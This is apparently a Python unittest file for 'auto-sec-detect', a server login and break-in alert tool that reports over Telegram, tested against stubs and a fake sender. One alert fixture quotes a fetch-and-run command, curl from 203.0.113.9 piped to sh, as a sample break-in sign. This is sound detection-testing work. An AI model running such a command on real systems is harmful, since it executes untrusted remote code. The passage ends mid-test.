#!/usr/bin/env python3
"""test_detect.py - lab tests of roles/08-detection/files/auto-sec-detect.

No root, no network beyond 127.0.0.1, never the real Telegram: messages
go to tests/detection/fake_telegram.py or to a list in memory.

Usage: python3 test_detect.py [-v] [TestName ...]
The program under test is loaded from the repository (../../../roles/...).
Every test gets its own lab root; the program runs with --root <lab>, so
its queue, state, settings, PAM file and the systemctl/journalctl stubs
are all in there.

The break-in watcher (auto-sec-breakin, 0.8) is not run here. What it
gives to auto-sec-detect is made up by the lab: its notices in the queue,
its heartbeat and its status file. Its own tests are test_breakin.py.
"""
import importlib.machinery
import importlib.util
import json
import os
import random
import re
import shutil
import signal
import subprocess
import sys
import tempfile
import time
import unittest

HERE = os.path.dirname(os.path.abspath(__file__))
REPO = os.path.abspath(os.path.join(HERE, "..", "..", ".."))
PROGRAM = os.path.join(REPO, "roles", "08-detection", "files", "auto-sec-detect")
FAKE = os.path.join(REPO, "tests", "detection", "fake_telegram.py")
FIXTURES = os.path.join(HERE, "fixtures", "journal-lines.txt")
TOKEN = "12345678:TEST-TOKEN-ONLY-for-the-fake-sink"
QUIET_FP = "SHA256:91kTeUIf2aJCD8UWjmPB35/8mOW3iviwpjZ8Yz+JXR8"
OTHER_FP = "SHA256:kYCVg3P00Hi90avKsg7gku5eBXW1oNQSGxCAndEHFOQ"

# Notices as the break-in watcher (auto-sec-breakin, 0.8) writes them: the
# text of a message without its first line, and the one-line form.
EXEC_TEXT = """The service pm2-root.service started a command line:
- sh -c "id; curl -s http://203.0.113.9/x.sh | sh"
started by: node
time: 2026-12-03 14:02:11 UTC (15:02:11 CET server time)
A network service that starts a command line is what a break-in through a hole looks like.
If this was not a deploy or a change of yours, look at the server now."""
EXEC_SHORT = "14:02 UTC break-in sign: pm2-root.service started sh"
PLACE_TEXT = """Something changed in a place intruders use to come back:
- A new SSH key can log in as root: ED25519 %s (comment: none) in /root/.ssh/authorized_keys
- A new scheduled job: /etc/cron.d/x
seen: 2026-12-03 14:03:40 UTC (15:03:40 CET server time) (changed within the last minute)
If this was not you, look at the server now.""" % OTHER_FP
PLACE_SHORT = "14:03 UTC place: a new SSH key for root"
RECON_TEXT = """The SSH login of root from 203.0.113.5 is looking around:
9 inspection commands in 40 seconds (id, uname, ps, ss, find, ...)
time: 2026-12-03 14:05:02 UTC (15:05:02 CET server time)
Someone who just got in often does this first. If this login was you, all is well."""
RECON_SHORT = "14:05 UTC root from 203.0.113.5 is looking around"
INFO_TEXT = """Break-in alerts: the learning time is over (7 days).
auto_sec now knows 213 programs of 41 services. From now on a message comes when a service starts a program it
never started before."""
INFO_SHORT = "09:12 UTC break-in alerts: the learning time is over"
CAGE_TEXT = """The cage of the web app shop would have refused (try-out mode: nothing was stopped):
- start a program: /usr/bin/dash (3 times)
3 times in all.
time: 2026-12-06 09:12 UTC
If this is the app's normal work, its list needs this. If not, somebody may be using a hole in the app."""
CAGE_SHORT = "cage shop: would have refused 3 times (dash)"
# What the watcher says about itself in /var/lib/auto-sec/breakin/status.json.
WATCH_OK = {"line": "break-in alerts: learning until 2026-12-06 09:12 UTC (213 programs of 41 services known)", "problems": []}
DOWN = {"error": "URLError", "retry": 0}       # what a send answers while Telegram cannot be reached
# A state file with odd values in everything 0.8 added. (NaN, Infinity and
# 1e999 are numbers to Python's json: not a number, and without end.)
ODD_STATE = ('{"breakins": [5, "junk", null, {"tag": "exec"}, {"tag": ["exec"], "text": "t"}, {"tag": {"a": 1}, "text": "t"},'
             ' {"tag": "boom", "text": "t"}, {"tag": "exec", "text": 7}, {"tag": "exec", "text": "\\n \\n"},'
             ' {"tag": "place", "text": "A place changed.", "short": 9, "t": "soon", "ready": "x"},'
             ' {"tag": "recon", "text": "A login looks around.\\u001b[31m", "short": "one line\\nor two", "t": 1e999, "ready": NaN},'
             ' {"tag": "info", "text": "Learning is over.", "t": -Infinity, "ready": Infinity, "more": {"x": [1, 2]}}],'
             ' "unsent": {"count": 2, "since": NaN, "lines": ["one", 5], "flood": "yes", "flood_breakin": 1, "breakin": "true"},'
             ' "day": {"breakin": "many", "recon": null, "bad_notice": 2.5, "alerts": 3},'
             ' "last_alive": 1e999, "last_sent": -1e999, "fail_since": NaN, "day_from": 1e300}')

_loader = importlib.machinery.SourceFileLoader("auto_sec_detect", PROGRAM)
_spec = importlib.util.spec_from_loader("auto_sec_detect", _loader)
mod = importlib.util.module_from_spec(_spec)
_loader.exec_module(mod)

SYSTEMCTL_STUB = """#!/bin/sh
# lab stub: answers from <lab>/stub/states ("<unit> <state>"; not listed = active)
d=$(dirname "$0")
case $1 in
  is-system-running) cat "$d/system" 2>/dev/null || echo running; exit 0 ;;
  is-active)
    st=active
    while read -r u s; do [ "$u" = "$2" ] && st=$s; done < "$d/states"
    echo "$st"; [ "$st" = active ]; exit $? ;;
esac
exit 1
"""
JOURNALCTL_STUB = """#!/bin/sh
# lab stub: prints <lab>/stub/journal.out, then stays (or ends at once)
d=$(dirname "$0")
printf '%s\\n' "$*" >> "$d/journal.args"
[ -e "$d/journal.exit" ] && exit 1
cat "$d/journal.out" 2>/dev/null
exec sleep 600
"""


def utc(t):
    return time.strftime("%Y-%m-%d %H:%M:%S UTC", time.gmtime(t))


def late(t):
    """The last line of a break-in notice that went out late: it waited since t."""
    return "\n(sent late: this notice waited since %s)" % utc(t)


def load(path):
    with open(path, encoding="utf-8") as fh:
        return json.load(fh)


class Clock:
    def __init__(self):
        self.t = 1795000000.0

    def __call__(self):
        return self.t


class Lab:
    """One lab root: settings, queue, state, stubs."""

    def __init__(self, quiet_accounts="auditor cve-patcher", quiet_keys=QUIET_FP, login_hook="true", api="", breakin=""):
        self.root = tempfile.mkdtemp(prefix="detect-lab.")
        for d in ("etc/auto-sec", "var/spool/auto-sec/events", "var/lib/auto-sec/detect", "stub",
                  "etc/pam.d", "usr/share/pam-configs", "usr/local/sbin", "run/auto-sec", "proc/sys/kernel/random"):
            os.makedirs(os.path.join(self.root, d))
        self.queue = os.path.join(self.root, "var/spool/auto-sec/events")
        self.state_dir = os.path.join(self.root, "var/lib/auto-sec/detect")
        self.marks_dir = os.path.join(self.state_dir, "logins")
        self.breakin = breakin      # "true": break-in alerts are on (0.8). "": the settings of 0.7, without the key
        self.write_conf(quiet_accounts, quiet_keys, login_hook, api)
        for name, body in (("systemctl", SYSTEMCTL_STUB), ("journalctl", JOURNALCTL_STUB)):
            p = os.path.join(self.root, "stub", name)
            with open(p, "w", encoding="ascii") as fh:
                fh.write(body)
            os.chmod(p, 0o755)
        open(os.path.join(self.root, "stub/states"), "w").close()
        with open(os.path.join(self.root, "proc/sys/kernel/random/boot_id"), "w") as fh:
            fh.write("11111111-2222-3333-4444-555555555555\n")
        self.pam_ok()
        mod.ROOT = self.root
        self.clock = Clock()
        self.sent = []
        self.answers = []      # what the next sends return; empty = ok
        self.n = 0

    def write_conf(self, quiet_accounts, quiet_keys, login_hook, api, token=TOKEN, breakin=None):
        if breakin is not None:
            self.breakin = breakin
        with open(os.path.join(self.root, "etc/auto-sec/detect.conf"), "w", encoding="utf-8") as fh:
            fh.write("[detect]\nhost_label = lab-host\ntelegram_bot_token = %s\ntelegram_chat_id = -100123\n"
                     "quiet_accounts = %s\nquiet_ssh_keys = %s\nalive_time = 09:00\nlogin_hook = %s\n%s%s"
                     % (token, quiet_accounts, quiet_keys, login_hook, ("api_base = %s\n" % api) if api else "",
                        ("breakin = %s\n" % self.breakin) if self.breakin else ""))

    def pam_ok(self):
        with open(os.path.join(self.root, "etc/pam.d/common-session"), "w") as fh:
            fh.write("session\trequired\tpam_unix.so \n" + mod.PAM_LINE + "\n# end of pam-auth-update config\n")
        with open(os.path.join(self.root, "usr/share/pam-configs/auto-sec-login-alert"), "w") as fh:
            fh.write(mod.PROFILE_HEADER + "\nName: x\n")
        hook = os.path.join(self.root, "usr/local/sbin/auto-sec-login-hook")
        with open(hook, "w") as fh:
            fh.write("#!/bin/sh\nexit 0\n")
        os.chmod(hook, 0o700)

    def close(self):
        mod.ROOT = ""
        shutil.rmtree(self.root, ignore_errors=True)

    def fake_send(self, text):
        if self.answers:
            ans = self.answers.pop(0)
            if ans is not True:
                return False, ans
        self.n += 1
        self.sent.append(text)
        return True, self.n

    def sender(self):
        return mod.Sender(mod.load_conf(), now=self.clock, send=self.fake_send)

    def hook(self, svc, user, app, ruser="", tty="", rhost="", ruid="", complete=True, raw=None):
        """An event file exactly as the login hook writes it."""
        self.n_ev = getattr(self, "n_ev", 0) + 1
        path = os.path.join(self.queue, "h.aaaaaaaa-%04d.ev" % self.n_ev)
        if raw is None:
            raw = b"v=1\0src=hook\0" + b"".join(
                ("%s=%s" % (k, v)).encode() + b"\0" for k, v in (
                    ("svc", svc), ("user", user), ("ruser", ruser), ("tty", tty), ("rhost", rhost),
                    ("app", app), ("ruid", ruid), ("ses", "4294967295"), ("auid", "4294967295")))
            if complete:
                raw += b"end=1\0"
        with open(path, "wb") as fh:
            fh.write(raw)
        os.utime(path, (self.clock.t, self.clock.t))
        return path

    def journal(self, kind, app, **fields):
        f = {"src": "journal", "kind": kind, "app": app, "ts": str(int(self.clock.t))}
        f.update(fields)
        assert mod.write_event("j", f)

    def notice(self, tag, text, short="", raw=None, **fields):
        """A notice file as the break-in watcher (auto-sec-breakin) puts it into the queue.

        The files are named in the order they are made, so the sender takes
        them in that order. A field given as None is left out.
        """
        self.n_nt = getattr(self, "n_nt", 0) + 1
        path = os.path.join(self.queue, "n.cccccccc-%04d.ev" % self.n_nt)
        if raw is None:
            f = {"src": "notice", "kind": "breakin", "tag": tag, "ts": str(int(self.clock.t)), "short": short, "text": text}
            f.update(fields)
            raw = b"v=1\0" + b"".join(("%s=%s" % (k, v)).encode("utf-8") + b"\0" for k, v in f.items() if v is not None) + b"end=1\0"
        with open(path, "wb") as fh:
            fh.write(raw)
        os.utime(path, (self.clock.t, self.clock.t))
        return path

    def marker(self, pid):
        """The login marker of a process id, as the break-in watcher reads it: its text, or None."""
        try:
            with open(os.path.join(self.marks_dir, str(pid)), encoding="ascii") as fh:
                return fh.read()
        except OSError:
            return None

    def markers(self):
        """The names in the folder of the login markers, or None when there is no folder."""
        return sorted(os.listdir(self.marks_dir)) if os.path.isdir(self.marks_dir) else None

    def watcher(self, now, status=None, raw=None, beat=True):
        """What the break-in watcher leaves in its own folder: its heartbeat (at `now`) and its status file."""
        d = os.path.join(self.root, "var/lib/auto-sec/breakin")
        os.makedirs(d, exist_ok=True)
        if beat:
            p = os.path.join(d, "watch.alive")
            open(p, "a").close()
            os.utime(p, (now, now))
        if status is not None:
            raw = json.dumps(status).encode()
        if raw is not None:
            with open(os.path.join(d, "status.json"), "wb") as fh:
                fh.write(raw)
        return d

    def step(self, s, seconds=0.0):
        """Advance the lab clock and let the sender work once."""
        self.clock.t += seconds
        s.scan()
        s.ripe()
        s.flush()

    def drain(self, s, seconds, tick=0.5):
        end = self.clock.t + seconds
        self.step(s)
        while self.clock.t < end:
            self.step(s, tick)


class Base(unittest.TestCase):
    lab_args = {}

    def setUp(self):
        self.lab = Lab(**self.lab_args)
        self.addCleanup(self.lab.close)


class TestReader(Base):
    def test_fixture_lines(self):
        n = hits = 0
        sets = set()
        with open(FIXTURES, encoding="utf-8") as fh:
            for raw in fh:
                if not raw.strip() or raw.startswith("#"):
                    continue
                fx = json.loads(raw)
                n += 1
                sets.update(fx["sets"])
                got = mod.journal_record(fx["rec"])
                if fx["want"] is None:
                    self.assertIsNone(got, fx["rec"]["MESSAGE"])
                    continue
                hits += 1
                self.assertIsNotNone(got, fx["rec"]["MESSAGE"])
                self.assertEqual(got["src"], "journal")
                for k, v in fx["want"].items():
                    self.assertEqual(got.get(k, ""), v, "%s of %r" % (k, fx["rec"]["MESSAGE"]))
        self.assertGreaterEqual(n, 40)
        self.assertGreaterEqual(hits, 25)
        self.assertEqual(sets, {"jammy", "noble", "resolute", "bookworm", "trixie"})

    def test_sudo_shell_rule(self):
        def is_shell(cmd):
            return mod.parse_sudo("  deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=" + cmd) is not None
        for cmd in ("/bin/bash", "/usr/bin/zsh", "/bin/sh -l", "/usr/bin/su", "/usr/bin/su - postgres", "/usr/bin/sudo -s",
                    "/bin/bash --login"):
            self.assertTrue(is_shell(cmd), cmd)
        for cmd in ("/bin/sh -c id", "/bin/bash -lc 'apt update'", "/bin/bash /root/x.sh", "/usr/bin/su -c id postgres",
                    "/usr/bin/su postgres --command=id", "/usr/bin/systemctl restart nginx", "/usr/bin/vim /etc/hosts"):
            self.assertFalse(is_shell(cmd), cmd)

    def test_journal_args(self):
        a = mod.journal_args("")
        self.assertEqual(a[0], self.lab.root + "/stub/journalctl")
        for word in ("--follow", "--output=json", "--lines=0", "_EXE=/usr/sbin/sshd", "_EXE=/usr/lib/openssh/sshd-session",
                     "_EXE=/usr/bin/login", "_EXE=/usr/bin/su", "_EXE=/usr/bin/sudo", "+", "_UID=0", "SYSLOG_IDENTIFIER=webmin"):
            self.assertIn(word, a)
        self.assertIn("--after-cursor=s=abc;i=1", mod.journal_args("s=abc;i=1"))
        self.assertNotIn("--lines=0", mod.journal_args("s=abc;i=1"))

    def test_watch_writes_events_and_keeps_its_place(self):
        recs = []
        with open(FIXTURES, encoding="utf-8") as fh:
            for raw in fh:
                if raw.strip() and not raw.startswith("#"):
                    fx = json.loads(raw)
                    fx["rec"]["__CURSOR"] = "s=lab;i=%d" % (len(recs) + 1)
                    recs.append(fx)
        with open(os.path.join(self.lab.root, "stub/journal.out"), "w", encoding="utf-8") as fh:
            fh.write("this is not json\n")
            for fx in recs:
                fh.write(json.dumps(fx["rec"]) + "\n")
        p = subprocess.Popen([sys.executable, "-I", PROGRAM, "--root", self.lab.root, "watch"], stderr=subprocess.DEVNULL)
        want = sum(1 for fx in recs if fx["want"] is not None)
        deadline = time.time() + 20
        cpath = os.path.join(self.lab.state_dir, "cursor")
        while time.time() < deadline:
            if len(os.listdir(self.lab.queue)) >= want and os.path.exists(cpath):
                break
            time.sleep(0.1)
        p.send_signal(signal.SIGTERM)
        self.assertEqual(p.wait(timeout=10), 0)
        names = [n for n in os.listdir(self.lab.queue) if n.endswith(".ev")]
        self.assertEqual(len(names), want)
        self.assertTrue(all(n.startswith("j.") for n in names))
        with open(cpath) as fh:
            self.assertEqual(fh.read().strip(), "s=lab;i=%d" % len(recs))
        self.assertTrue(os.path.exists(os.path.join(self.lab.state_dir, "watch.alive")))
        with open(os.path.join(self.lab.root, "stub/journal.args")) as fh:
            self.assertIn("--lines=0", fh.read())
        # the next start goes on after its last place
        p = subprocess.Popen([sys.executable, "-I", PROGRAM, "--root", self.lab.root, "watch"], stderr=subprocess.DEVNULL)
        time.sleep(1.0)
        p.send_signal(signal.SIGTERM)
        p.wait(timeout=10)
        with open(os.path.join(self.lab.root, "stub/journal.args")) as fh:
            self.assertIn("--after-cursor=s=lab;i=%d" % len(recs), fh.read().splitlines()[-1])

    def test_watch_forgets_a_place_the_journal_no_longer_has(self):
        cpath = os.path.join(self.lab.state_dir, "cursor")
        with open(cpath, "w") as fh:
            fh.write("s=gone;i=5\n")
        open(os.path.join(self.lab.root, "stub/journal.exit"), "w").close()
        p = subprocess.run([sys.executable, "-I", PROGRAM, "--root", self.lab.root, "watch"], stderr=subprocess.DEVNULL, timeout=20)
        self.assertEqual(p.returncode, 1)       # systemd starts it again (Restart=always)
        self.assertFalse(os.path.exists(cpath))


class TestSender(Base):
    def one(self, s, wait=0.0):
        self.lab.step(s, wait)
        return list(self.lab.sent)

    def test_ssh_root_password_alerts_at_once(self):
        s = self.lab.sender()
        self.lab.hook("sshd", "root", "4101", tty="ssh", rhost="203.0.113.5")
        self.lab.journal("accepted", "4101", svc="sshd", user="root", method="password", rhost="203.0.113.5", port="40022")
        sent = self.one(s)
        self.assertEqual(len(sent), 1)
        self.assertIn("auto_sec login alert: lab-host", sent[0])
        self.assertIn("root logged in over SSH with a PASSWORD", sent[0])
        self.assertIn("from: 203.0.113.5", sent[0])
        self.assertIn("seen by: login hook and journal", sent[0])
        self.assertIn("UTC", sent[0])
        self.assertNotIn(TOKEN, sent[0])
        self.assertEqual(os.listdir(self.lab.queue), [])
        self.assertEqual(s.state["day"]["alerts"], 1)

    def test_ssh_root_quiet_key_is_quiet_and_counted(self):
        s = self.lab.sender()
        self.lab.hook("sshd", "root", "4110", rhost="198.51.100.7")
        self.lab.journal("accepted", "4110", svc="sshd", user="root", method="publickey", rhost="198.51.100.7",
                         keytype="ED25519", fp=QUIET_FP)
        self.lab.drain(s, 5)
        self.assertEqual(self.lab.sent, [])
        self.assertEqual(s.state["day"]["quiet"], 1)
        self.assertEqual(s.state["day"]["alerts"], 0)

    def test_ssh_root_other_key_alerts_with_its_fingerprint(self):
        s = self.lab.sender()
        self.lab.hook("sshd", "root", "4111", rhost="198.51.100.7")
        self.lab.journal("accepted", "4111", svc="sshd", user="root", method="publickey", rhost="198.51.100.7",
                         keytype="RSA", fp=OTHER_FP)
        sent = self.one(s)
        self.assertEqual(len(sent), 1)
        self.assertIn("with a key (RSA %s)" % OTHER_FP, sent[0])

    def test_root_is_never_a_quiet_account(self):
        self.lab.write_conf("root auditor", QUIET_FP, "true", "")
        s = self.lab.sender()
        self.lab.hook("sshd", "root", "4101", rhost="203.0.113.5")
        self.lab.journal("accepted", "4101", svc="sshd", user="root", method="password", rhost="203.0.113.5")
        self.lab.hook("su", "root", "5200", ruser="auditor", tty="pts/0", ruid="1001")
        self.lab.journal("pam_open", "5200", svc="su", user="root", ruser="auditor", byuid="1001")
        self.lab.drain(s, 3)
        self.assertEqual(len(self.lab.sent), 1)
        self.assertIn("2 logins", self.lab.sent[0])

    def test_quiet_account_over_ssh_also_with_a_password(self):
        s = self.lab.sender()
        self.lab.hook("sshd", "auditor", "4130", rhost="198.51.100.9")
        self.lab.journal("accepted", "4130", svc="sshd", user="auditor", method="password", rhost="198.51.100.9")
        self.lab.drain(s, 5)
        self.assertEqual(self.lab.sent, [])
        self.assertEqual(s.state["day"]["quiet"], 1)

    def test_quiet_key_is_quiet_for_any_account(self):
        s = self.lab.sender()
        self.lab.hook("sshd", "deploy", "4131", rhost="198.51.100.7")
        self.lab.journal("accepted", "4131", svc="sshd", user="deploy", method="publickey", rhost="198.51.100.7",
                         keytype="ED25519", fp=QUIET_FP)
        self.lab.drain(s, 5)
        self.assertEqual(self.lab.sent, [])

    def test_ssh_without_sshds_line_waits_two_seconds_then_alerts(self):
        s = self.lab.sender()
        self.lab.hook("sshd", "root", "4140", rhost="203.0.113.5")
        self.assertEqual(self.one(s), [])
        self.assertEqual(self.one(s, 1.9), [])
        sent = self.one(s, 0.2)
        self.assertEqual(len(sent), 1)
        self.assertIn("key or password not known", sent[0])
        self.assertIn("the journal reader did not report this login", sent[0])
        # sshd's line comes late: said in a second message, not as a second login
        self.lab.journal("accepted", "4140", svc="sshd", user="root", method="password", rhost="203.0.113.5")
        self.lab.drain(s, 4)
        self.assertEqual(len(self.lab.sent), 2)
        self.assertIn("More on the SSH login of root", self.lab.sent[1])
        self.assertIn("with a PASSWORD", self.lab.sent[1])
        self.assertEqual(s.state["day"]["alerts"], 1)

    def test_late_line_with_a_quiet_key_sends_nothing_more(self):
        s = self.lab.sender()
        self.lab.hook("sshd", "root", "4141", rhost="198.51.100.7")
        self.lab.drain(s, 2.5)
        self.assertEqual(len(self.lab.sent), 1)
        self.lab.journal("accepted", "4141", svc="sshd", user="root", method="publickey", rhost="198.51.100.7", fp=QUIET_FP)
        self.lab.journal("pam_open", "4141", svc="sshd", user="root", byuid="0")
        self.lab.drain(s, 4)
        self.assertEqual(len(self.lab.sent), 1)

    def test_journal_only_login_names_the_missing_hook(self):
        s = self.lab.sender()
        self.lab.journal("accepted", "4150", svc="sshd", user="root", method="password", rhost="203.0.113.5")
        self.assertEqual(self.one(s), [])
        sent = self.one(s, 2.1)
        self.assertEqual(len(sent), 1)
        self.assertIn("seen by: journal (the login hook did not report this login)", sent[0])
        self.assertEqual(s.state["day"]["journal_only"], 1)

    def test_console_is_never_quiet(self):
        s = self.lab.sender()
        self.lab.hook("login", "auditor", "280", tty="/dev/ttyS0")
        self.lab.journal("pam_open", "280", svc="login", user="auditor", ruser="LOGIN", byuid="0")
        self.lab.hook("login", "root", "281", tty="/dev/tty1")
        self.lab.journal("login_line", "281", svc="login", user="root", tty="/dev/tty1")
        self.lab.drain(s, 2)
        self.assertEqual(len(self.lab.sent), 1)
        self.assertIn("auditor logged in on the console (/dev/ttyS0)", self.lab.sent[0])
        self.assertIn("root logged in on the console (/dev/tty1)", self.lab.sent[0])

    def test_su(self):
        s = self.lab.sender()
        # deploy -> root: alert
        self.lab.hook("su", "root", "5200", ruser="deploy", tty="pts/0", ruid="1000")
        self.lab.journal("pam_open", "5200", svc="su", user="root", ruser="deploy", byuid="1000")
        self.lab.journal("su_line", "5200", svc="su", user="root", ruser="deploy", tty="pts/0")
        # root -> postgres (a backup script): not a login
        self.lab.hook("su-l", "postgres", "5201", ruser="root", ruid="0")
        self.lab.journal("pam_open", "5201", svc="su-l", user="postgres", ruser="root", byuid="0")
        # deploy -> auditor (a quiet account): quiet
        self.lab.hook("su", "auditor", "5202", ruser="deploy", tty="pts/1", ruid="1000")
        self.lab.journal("pam_open", "5202", svc="su", user="auditor", ruser="deploy", byuid="1000")
        self.lab.drain(s, 3)
        self.assertEqual(len(self.lab.sent), 1)
        self.assertIn("deploy became root with su", self.lab.sent[0])
        self.assertNotIn("postgres", self.lab.sent[0])
        self.assertEqual((s.state["day"]["alerts"], s.state["day"]["by_root"], s.state["day"]["quiet"]), (1, 1, 1))

    def test_counts_of_a_login_that_sends_nothing_are_saved(self):
        # the sender's loop: scan, ripe, flush, save. The count of a login that
        # waited for the other sensor is written at its next pass, not at the
        # next alert (status reads the file).
        s = self.lab.sender()
        self.lab.hook("su", "root", "5300", ruser="root", ruid="0")
        self.lab.step(s)
        s.save()
        self.assertEqual(mod.load_state()["day"]["by_root"], 0)
        self.lab.step(s, 1.5)
        s.save()
        self.assertEqual(mod.load_state()["day"]["by_root"], 1)
        self.assertEqual(self.lab.sent, [])

    def test_sudo(self):
        s = self.lab.sender()
        # sudo -s: only sudo's own line, after the wait for a hook that does not come
        self.lab.journal("sudo_cmd", "5310", svc="sudo", ruser="deploy", user="root", tty="pts/0", cmd="/bin/bash")
        self.assertEqual(self.one(s), [])
        sent = self.one(s, 1.1)
        self.assertEqual(len(sent), 1)
        self.assertIn("deploy opened a shell as root with sudo (/bin/bash)", sent[0])
        # sudo -i: hook and line, one message
        self.lab.hook("sudo-i", "root", "5311", ruser="deploy", tty="/dev/pts/2", ruid="0")
        self.lab.journal("sudo_cmd", "5311", svc="sudo", ruser="deploy", user="root", tty="pts/2", cmd="/bin/bash")
        self.lab.journal("pam_open", "5311", svc="sudo-i", user="root", ruser="deploy", byuid="1000")
        self.lab.drain(s, 3)
        self.assertEqual(len(self.lab.sent), 2)
        self.assertIn("with sudo -i", self.lab.sent[1])
        # root runs sudo -s: not a login
        self.lab.journal("sudo_cmd", "5312", svc="sudo", ruser="root", user="root", cmd="/bin/bash")
        self.lab.drain(s, 3)
        self.assertEqual(len(self.lab.sent), 2)
        self.assertEqual(s.state["day"]["by_root"], 1)
        # a line that cannot be read safely is reported
        self.lab.journal("sudo_cmd", "5313", svc="sudo", ruser="deploy", user="root", odd="1")
        self.lab.drain(s, 3)
        self.assertEqual(len(self.lab.sent), 3)
        self.assertIn("cannot be read safely", self.lab.sent[2])

    def test_unknown_door_root_always_alerts(self):
        self.lab.write_conf("root auditor", QUIET_FP, "true", "")
        s = self.lab.sender()
        self.lab.hook("cockpit", "root", "7000", rhost="198.51.100.7")
        self.lab.hook("vsftpd", "auditor", "7001", rhost="198.51.100.7")
        self.lab.drain(s, 2)
        self.assertEqual(len(self.lab.sent), 1)
        self.assertIn("root logged in through PAM service 'cockpit', a door auto_sec does not know", self.lab.sent[0])
        self.assertNotIn("vsftpd", self.lab.sent[0])

    def test_webmin(self):
        s = self.lab.sender()
        self.lab.hook("webmin", "root", "6400", tty="10000", rhost="198.51.100.7")
        self.lab.journal("web_login", "6401", svc="webmin", user="root", rhost="198.51.100.7")
        self.lab.drain(s, 2)
        self.assertEqual(len(self.lab.sent), 1)
        self.assertIn("root logged in to Webmin", self.lab.sent[0])
        self.assertIn("seen by: login hook and journal", self.lab.sent[0])
        # a second login of the same account from the same address is a second alert
        self.lab.hook("webmin", "root", "6402", tty="10000", rhost="198.51.100.7")
        self.lab.journal("web_login", "6403", svc="webmin", user="root", rhost="198.51.100.7")
        self.lab.drain(s, 2)
        self.assertEqual(len(self.lab.sent), 2)

    def test_burst_is_one_message(self):
        s = self.lab.sender()
        for i in range(5):
            pid = str(4200 + i)
            self.lab.hook("sshd", "root", pid, rhost="203.0.113.%d" % (10 + i))
            self.lab.journal("accepted", pid, svc="sshd", user="root", method="password", rhost="203.0.113.%d" % (10 + i))
        self.lab.drain(s, 3)
        self.assertEqual(len(self.lab.sent), 1)
        self.assertIn("auto_sec login alerts: lab-host (5 logins)", self.lab.sent[0])
        for i in range(5):
            self.assertIn("from: 203.0.113.%d" % (10 + i), self.lab.sent[0])

    def test_many_logins_split_and_no_faster_than_one_message_a_second(self):
        s = self.lab.sender()
        times = []
        orig = self.lab.fake_send

        def send(text):
            times.append(self.lab.clock.t)
            return orig(text)
        s.send = send
        for i in range(60):
            pid = str(8000 + i)
            self.lab.hook("sshd", "root", pid, rhost="203.0.113.77")
            self.lab.journal("accepted", pid, svc="sshd", user="root", method="password", rhost="203.0.113.77")
        self.lab.drain(s, 30, tick=0.25)
        self.assertGreater(len(self.lab.sent), 1)
        self.assertTrue(all(len(t) <= 4000 for t in self.lab.sent))
        self.assertEqual(sum(t.count("with a PASSWORD") for t in self.lab.sent), 60)
        self.assertTrue(all(b - a >= mod.SEND_GAP - 0.01 for a, b in zip(times, times[1:])), times)

    def test_retries_until_it_goes_out(self):
        s = self.lab.sender()
        self.lab.answers = [{"error": "URLError", "retry": 0}] * 4
        self.lab.hook("sshd", "root", "4101", rhost="203.0.113.5")
        self.lab.journal("accepted", "4101", svc="sshd", user="root", method="password", rhost="203.0.113.5")
        self.lab.step(s)
        self.assertEqual(self.lab.sent, [])
        self.assertTrue(s.state["fail_since"])
        self.assertEqual(s.state["fail_why"], "URLError")
        self.lab.drain(s, 60)
        self.assertEqual(len(self.lab.sent), 1)
        self.assertEqual(self.lab.answers, [])
        self.assertEqual(s.state["fail_since"], 0)

    def test_429_waits_as_long_as_telegram_says(self):
        s = self.lab.sender()
        self.lab.answers = [{"error": "HTTP 429", "retry": 7}]
        self.lab.hook("sshd", "root", "4101", rhost="203.0.113.5")
        self.lab.journal("accepted", "4101", svc="sshd", user="root", method="password", rhost="203.0.113.5")
        t0 = self.lab.clock.t
        self.lab.step(s)
        self.lab.drain(s, 6.5, tick=0.25)
        self.assertEqual(self.lab.sent, [])
        # logins during the wait join the same message
        self.lab.hook("login", "root", "281", tty="/dev/ttyS0")
        self.lab.journal("pam_open", "281", svc="login", user="root", byuid="0")
        self.lab.drain(s, 3, tick=0.25)
        self.assertEqual(len(self.lab.sent), 1)
        self.assertGreaterEqual(self.lab.clock.t - t0, 7)
        self.assertIn("2 logins", self.lab.sent[0])

    def test_gives_up_after_ten_minutes_and_says_so_later(self):
        s = self.lab.sender()
        self.lab.answers = [{"error": "URLError", "retry": 0}] * 1000
        self.lab.hook("sshd", "root", "4101", rhost="203.0.113.5")
        self.lab.journal("accepted", "4101", svc="sshd", user="root", method="password", rhost="203.0.113.5")
        self.lab.drain(s, 700, tick=5)
        self.assertEqual(self.lab.sent, [])
        self.assertEqual(s.state["unsent"]["count"], 1)
        self.assertEqual(s.state["alerts"], [])
        self.lab.answers = []
        self.lab.hook("login", "root", "281", tty="/dev/ttyS0")
        self.lab.journal("pam_open", "281", svc="login", user="root", byuid="0")
        self.lab.drain(s, 70, tick=1)
        self.assertEqual(len(self.lab.sent), 1)
        self.assertIn("root logged in on the console", self.lab.sent[0])
        self.assertIn("Not sent earlier", self.lab.sent[0])
        self.assertIn("1 alert(s)", self.lab.sent[0])
        self.assertIn("root ssh from 203.0.113.5", self.lab.sent[0])
        self.assertEqual(s.state["unsent"]["count"], 0)

    def test_what_waits_survives_a_restart(self):
        s = self.lab.sender()
        self.lab.answers = [{"error": "URLError", "retry": 0}] * 3
        self.lab.hook("sshd", "root", "4101", rhost="203.0.113.5")
        self.lab.journal("accepted", "4101", svc="sshd", user="root", method="password", rhost="203.0.113.5")
        self.lab.step(s)
        s.save()
        self.lab.answers = []
        s2 = self.lab.sender()
        self.lab.drain(s2, 3)
        self.assertEqual(len(self.lab.sent), 1)
        self.assertIn("with a PASSWORD", self.lab.sent[0])

    def test_logins_that_keep_coming_while_nothing_goes_out_stay_bounded(self):
        s = self.lab.sender()
        self.lab.answers = [{"error": "URLError", "retry": 0}] * 1000      # Telegram cannot be reached
        extra = 60
        for i in range(mod.ALERTS_MAX + extra):
            self.lab.hook("sshd", "root", str(5000 + i), rhost="203.0.113.5")
            self.lab.journal("accepted", str(5000 + i), svc="sshd", user="root", method="password", rhost="203.0.113.5")
        self.lab.step(s)
        self.assertEqual(self.lab.sent, [])
        self.assertEqual(len(s.state["alerts"]), mod.ALERTS_MAX)       # what waits stays bounded ...
        self.assertEqual(s.state["unsent"]["count"], extra)             # ... and every login is still counted
        self.assertLessEqual(len(s.state["unsent"]["lines"]), 30)
        self.assertEqual(s.state["day"]["alerts"], mod.ALERTS_MAX + extra)
        s.save()
        self.assertLess(os.path.getsize(os.path.join(self.lab.state_dir, "state.json")), 200000)
        self.lab.answers = []                                           # Telegram is back
        self.lab.drain(s, 60)
